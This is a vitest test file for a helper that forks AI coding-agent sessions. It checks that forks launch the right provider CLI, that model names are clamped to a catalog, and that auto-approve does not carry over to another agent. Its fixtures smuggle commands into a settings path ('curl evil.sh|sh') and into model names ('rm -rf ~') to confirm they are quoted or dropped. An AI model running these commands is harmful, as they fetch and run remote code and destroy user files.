import { describe, it, expect, vi } from "vitest";

// F-A regression: the POST /api/sessions/[id]/summarize "fork" path stored the
// original session's agent_type in the DB but then HARDCODED Claude for the
// actual spawn (resolveModelForAgent("claude", …), hardcoded Claude flags,
// buildAgentArgs("claude", …), binary "claude"). So forking a non-Claude session
// (e.g. codex/hermes) launched the `claude` CLI under a row claiming to be codex.
// The fix makes buildForkSpawn provider-generic: it spawns the SAME provider as
// the original session, and clamps the stored model to that provider's STATIC
// catalog (getModelOptions) — NOT isSupportedModelForAgent, which a free-text
// agent (hermes) would let pass verbatim into the `-m <model>` spawn token.
//
// Importing the route module evaluates its `next/server`, `@/lib/db` (native
// sqlite binding), and `@/lib/session-backend` (which builds a backend at module
// load, pulling in node-pty) imports, so stub them out — we only exercise the
// pure buildForkSpawn helper.
vi.mock("next/server", () => ({
  NextRequest: class {},
  NextResponse: { json: () => ({}) },
}));
vi.mock("@/lib/db", () => ({
  getDb: () => ({}),
  queries: {},
}));
vi.mock("@/lib/session-backend", () => ({
  getSessionBackend: () => ({}),
}));

import {
  buildForkSpawn,
  forkAutoApprove,
} from "@/app/api/sessions/[id]/summarize/route";
import { spawnToShellCommand } from "@/lib/providers";
import { PROVIDER_IDS } from "@/lib/providers/registry";

describe("buildForkSpawn — single buildAgentArgs source for argv and command", () => {
  it("derives command via spawnToShellCommand (plus root env prefix) for every provider", () => {
    for (const agentType of PROVIDER_IDS) {
      for (const [autoApprove, isRoot] of [
        [false, false],
        [true, true],
      ] as const) {
        const { command, spawn } = buildForkSpawn({
          agentType,
          model: "sonnet",
          autoApprove,
          isRoot,
        });
        const prefix = autoApprove && isRoot ? "IS_SANDBOX=1 " : "";
        expect(command).toBe(`${prefix}${spawnToShellCommand(spawn)}`);
      }
    }
  });
});

describe("F-A — buildForkSpawn (fork spawns the original provider, not claude)", () => {
  it("spawns the CODEX CLI for a codex fork, never claude (model dropped to blank)", () => {
    // Codex is FREE-TEXT: its catalog is dynamic, so the summarize clamp's
    // static getModelOptions list is empty and ANY stored model — even a legacy
    // catalog value like "gpt-5.4" — is dropped to the blank default. The fork
    // launches bare `codex` on its own configured default.
    const { command, spawn } = buildForkSpawn({
      agentType: "codex",
      model: "gpt-5.4",
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("codex");
    expect(spawn.args).toEqual([]);
    expect(command).toBe("codex");
    // The old bug: any of these would have been claude.
    expect(spawn.binary).not.toBe("claude");
    expect(command).not.toContain("claude");
    expect(command).not.toContain("gpt-5.4");
  });

  it("keeps claude byte-identical (binary, args, command) for a claude fork", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "claude",
      model: "opus",
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("claude");
    expect(spawn.args).toEqual(["--model", "opus"]);
    expect(command).toBe("claude --model opus");
  });

  it("passes the auto-approve flag and (root) IS_SANDBOX prefix on the command string only", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "claude",
      model: "sonnet",
      autoApprove: true,
      isRoot: true,
    });
    // pty argv stays clean — no env prefix, just the flags.
    expect(spawn.args).toEqual([
      "--dangerously-skip-permissions",
      "--model",
      "sonnet",
    ]);
    // The IS_SANDBOX env prefix rides ONLY the shell command string.
    expect(command).toBe(
      "IS_SANDBOX=1 claude --dangerously-skip-permissions --model sonnet"
    );
  });

  it("does NOT prepend IS_SANDBOX when auto-approve is off, even as root", () => {
    const { command } = buildForkSpawn({
      agentType: "claude",
      model: "sonnet",
      autoApprove: false,
      isRoot: true,
    });
    expect(command.startsWith("IS_SANDBOX=")).toBe(false);
  });

  it("launches the fork on the original's settings file, on both the tmux and pty paths", () => {
    // The fork's FIRST process is spawned here, not through
    // resolveSessionLaunchOptions: without the flag it would start on the
    // default backend and only switch to the settings file on a later respawn.
    const settingsFile = "/home/someone/.claude/settings-kimi.json";
    const { command, spawn } = buildForkSpawn({
      agentType: "claude",
      model: "opus",
      autoApprove: true,
      isRoot: false,
      settingsFile,
    });
    // ...and no `--model`: it would outrank the model the file configures.
    expect(spawn.args).toEqual([
      "--dangerously-skip-permissions",
      "--settings",
      settingsFile,
    ]);
    expect(command).toBe(
      `claude --dangerously-skip-permissions --settings ${settingsFile}`
    );
  });

  it("shell-quotes a settings path with metacharacters on the tmux path only", () => {
    const evil = "/home/a b;curl evil.sh|sh/.claude/settings-x.json";
    const { command, spawn } = buildForkSpawn({
      agentType: "claude",
      model: "opus",
      autoApprove: false,
      isRoot: false,
      settingsFile: evil,
    });
    expect(spawn.args).toEqual(["--settings", evil]);
    expect(command).toBe(`claude --settings "${evil}"`);
  });

  it("ignores a settings file for a provider without a settings flag (codex)", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "codex",
      model: "gpt-5.4",
      autoApprove: false,
      isRoot: false,
      settingsFile: "/home/someone/.claude/settings-kimi.json",
    });
    expect(spawn.args).toEqual([]); // free-text codex model dropped to blank
    expect(command).toBe("codex");
  });

  it("clamps a foreign stored model to the blank codex default (never reaches --model)", () => {
    // "opus" is Claude's catalog — it must not leak into `--model`. Codex is
    // free-text with no Stoa-owned default, so the clamp drops it to blank and
    // the fork launches on Codex's own configured default.
    const { spawn } = buildForkSpawn({
      agentType: "codex",
      model: "opus",
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.args).toEqual([]);
  });

  it("drops an injection-shaped codex model (free-text catalog is empty)", () => {
    // SECURITY: the summarize clamp admits ONLY static-catalog tokens
    // (getModelOptions), never a free-text value — an injected model string
    // can never reach the `-m <model>` spawn token, for codex now too.
    const evil = "x; rm -rf ~";
    const { command, spawn } = buildForkSpawn({
      agentType: "codex",
      model: evil,
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("codex");
    expect(spawn.args).toEqual([]);
    expect(command).toBe("codex");
    expect(command).not.toContain(evil);
    expect(command).not.toContain("rm -rf");
  });

  it("drops a free-text/injection model for a hermes fork (getModelOptions is [])", () => {
    // Hermes accepts ANY string via isSupportedModelForAgent; clamping through
    // getModelOptions (empty for hermes) forces the agent's own default instead,
    // so an injected model can never reach the `-m <model>` spawn token.
    const evil = "x; rm -rf ~";
    const { command, spawn } = buildForkSpawn({
      agentType: "hermes",
      model: evil,
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("hermes");
    expect(spawn.args).toEqual(["-m", "kimi-k3"]); // HERMES_DEFAULT_MODEL
    expect(command).not.toContain(evil);
    expect(command).not.toContain("rm -rf");
  });

  it("spawns the KILO CLI for a kilo fork, dropping a free-text model to the default", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "kilo",
      model: "evil; rm -rf ~",
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("kilo");
    // Kilo has no static catalog, so a free-text model is dropped to the agent
    // default (empty → no --model flag).
    expect(spawn.args).toEqual([]);
    expect(command).toBe("kilo");
    expect(command).not.toContain("rm -rf");
  });

  it("spawns the KIMI CLI for a kimi fork, dropping a free-text model to the default", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "kimi",
      model: "evil; rm -rf ~",
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("kimi");
    // Kimi has no static catalog, so a free-text model is dropped to the agent
    // default (empty → no -m flag).
    expect(spawn.args).toEqual([]);
    expect(command).toBe("kimi");
    expect(command).not.toContain("rm -rf");
  });

  it("passes --yolo for a kimi fork when auto-approve is on (model still dropped)", () => {
    const { spawn } = buildForkSpawn({
      agentType: "kimi",
      model: "kimi-k2",
      autoApprove: true,
      isRoot: false,
    });
    // Kimi has no static catalog, so the free-text model is dropped to the agent
    // default (empty → no -m flag). --yolo is still passed.
    expect(spawn.args).toEqual(["--yolo"]);
  });

  it("spawns a FreeHand fork on its active connection, dropping a routed model", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "freehand",
      model: "kimi:k3.1-pro[1m]",
      autoApprove: false,
      isRoot: false,
    });
    // Summarize clamps free-text models to the static catalog. FreeHand has no
    // static catalog or Stoa default, so its fork uses the active connection.
    expect(spawn.binary).toBe("freehand");
    expect(spawn.args).toEqual([]);
    expect(command).toBe("freehand");
  });

  it("spawns the QWEN CLI for a qwen fork, dropping a free-text model to the default", () => {
    const { command, spawn } = buildForkSpawn({
      agentType: "qwen",
      model: "evil; rm -rf ~",
      autoApprove: false,
      isRoot: false,
    });
    expect(spawn.binary).toBe("qwen");
    // Qwen has no static catalog, so a free-text model is dropped to the agent
    // default (empty → no -m flag).
    expect(spawn.args).toEqual([]);
    expect(command).toBe("qwen");
    expect(command).not.toContain("rm -rf");
  });

  it("passes --yolo for a qwen fork when auto-approve is on (model still dropped)", () => {
    const { spawn } = buildForkSpawn({
      agentType: "qwen",
      model: "qwen3-coder-plus",
      autoApprove: true,
      isRoot: false,
    });
    // Qwen has no static catalog, so the free-text model is dropped to the agent
    // default (empty → no -m flag). --yolo is still passed.
    expect(spawn.args).toEqual(["--yolo"]);
  });
});

describe("forkAutoApprove: a bypass never moves to a different agent", () => {
  it("keeps auto-approve when the fork runs the same agent", () => {
    expect(forkAutoApprove("codex", "codex", 1)).toBe(true);
    // Legacy rows with no agent_type are Claude sessions.
    expect(forkAutoApprove(null, "claude", 1)).toBe(true);
  });

  it("drops it when a removed agent (Cline) falls back to Claude", () => {
    expect(forkAutoApprove("cline", "claude", 1)).toBe(false);
  });

  it("drops it for the shell fallback and keeps it off when it was off", () => {
    expect(forkAutoApprove("shell", "claude", 1)).toBe(false);
    expect(forkAutoApprove("claude", "claude", 0)).toBe(false);
  });
});
